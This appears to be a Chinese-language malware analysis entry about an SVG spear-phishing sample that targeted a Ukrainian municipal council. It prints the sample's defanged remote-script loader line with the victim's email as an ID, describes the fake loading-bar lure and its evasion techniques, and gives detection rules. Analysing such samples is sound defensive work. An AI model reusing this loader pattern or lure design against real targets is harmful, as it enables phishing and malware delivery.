---
title: "乌克兰市政定向鱼叉 Dokument_05.25_293493.svg（2025-08 针对德罗霍贝奇市政府 foreignObject 假加载进度条投递实样）"
type: sample_analysis
track: "APT攻击"
platform: "Web"
family: "UKR-Gov-SVG-SpearPhish"
sha256: "369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55"
first_seen: "2025-08-24"
source_pool: "live_malwarebazaar"
parent_event: "[APT] UAC-0050假冒乌克兰政务与财务催缴邮件诱导运行Remcos木马.md"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\369da0a0122b34aa\369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.svg"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip"
attack_surface: ["Web-SVG-ForeignObject-SpearPhish", "Gov-Municipal-Targeted-Delivery"]
coercion_mechanisms: ["fake-official-document-loading-bar", "targeted-gov-email-tracking-id"]
evasion_techniques: ["svg-foreignobject-xhtml-embedding", "remote-php-stage-with-victim-id", "animated-progress-bar-distraction", "inline-base64-svg-background"]
solvable_layers: ["SG", "page-tagger", "3B-Agent"]
---

# 乌克兰市政定向鱼叉 Dokument_05.25_293493.svg（2025-08 针对德罗霍贝奇市政府 foreignObject 假加载进度条投递实样）

> **实测定位**：Wave 37 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55` |
| **原始交付文件名 / 归档** | `Dokument_05.25_293493.svg` |
| **归属家族 / 赛道** | `UKR-Gov-SVG-SpearPhish` / **APT攻击**（`Web`） |
| **首次捕获 / 归档日期** | `2025-08-24`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `18,247` 字节 |
| **本地落盘路径（永久留存）** | [369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/369da0a0122b34aa/369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.svg) |
| **本地归档路径** | [369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip) |
| **父级事件档案** | [[[APT] UAC-0050假冒乌克兰政务与财务催缴邮件诱导运行Remcos木马]] |

## 2. 核心发现摘要

2025-08-24 捕获的 17.99 KB 乌克兰地方政府定向鱼叉 SVG 附件 `Dokument_05.25_293493.svg`（MalwareBazaar 标签 `UKR`）。样本在 `<foreignObject>` 内完整构建高仿公文在线预览界面与 10%->100% 假进度条动画（`startAnim()`）稳住收件人，同时于顶部隐蔽加载远端恶意脚本 **`hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua`**——URL 查询参数 `id=` 明文锁定乌克兰利沃夫州德罗霍贝奇市政府（Drohobych City Council）官方信息技术邮箱，实证国家级/地区冲突鱼叉行动已全面将 `.svg` 作为绕过邮件安全网关的公文诱饵载体。

## 3. 逆向与静态结构实证

- 精准政务目标锁定：`<script src="hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua">` 将目标市政官邮直接编码为二阶段脚本请求标识，便于攻击者按目标身份实施指纹过滤与差异化投递（非目标 IP/UA 可返回空脚本规避沙箱）。
- 视觉心理稳控动画：内嵌 15 KB 级 `data:image/svg+xml;base64,...` 精致公文背景与 Google `Inter` 字体，并运行 `setInterval(..., 100)` 驱动 9 秒假加载进度条（10% 递增至 100%）切换 `#wait` 与 `#loaded` 界面，掩护 `downloadSet()` 触发下载或凭证窃取。
- 与 UAC-0050/俄乌冲突鱼叉战术高度一致：以编号化公文名 `Dokument_05.25_293493.svg` 替代传统宏文档与 ZIP，借浏览器原生渲染 `foreignObject` 规避办公软件宏禁用策略。

## 4. 完整诱导与攻击链还原

向乌克兰德罗霍贝奇市政府邮箱定点发送 `Dokument_05.25_293493.svg` -> 职员双击由浏览器打开 -> 假进度条动画制造正在解密官方公文的错觉 -> 后台向 `gbotupdate19xx[.]com/script.php?id=<目标政务邮箱>` 拉取定制二阶段下载/钓鱼脚本并调用 `downloadSet()` 投递载荷。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`Web-SVG-ForeignObject-SpearPhish`, `Gov-Municipal-Targeted-Delivery`
- **诱导心理机制**：`fake-official-document-loading-bar`, `targeted-gov-email-tracking-id`
- **对抗逃逸特征**：`svg-foreignobject-xhtml-embedding`, `remote-php-stage-with-victim-id`, `animated-progress-bar-distraction`, `inline-base64-svg-background`
- **分层落地判定**：`SG` 针对 `.svg` 含 `<foreignObject>` 跨域加载外部 `<script src="http://.../*.php?id=*@*">` 特征实施最高优先级拦截；`page-tagger` 识别本地打开 `.svg` 内伪造文档加载进度条 + 外部脚本动态注入；`3B-Agent` 结合政务域名参数追踪与可疑下载触发立即阻断并上报定向鱼叉事件。
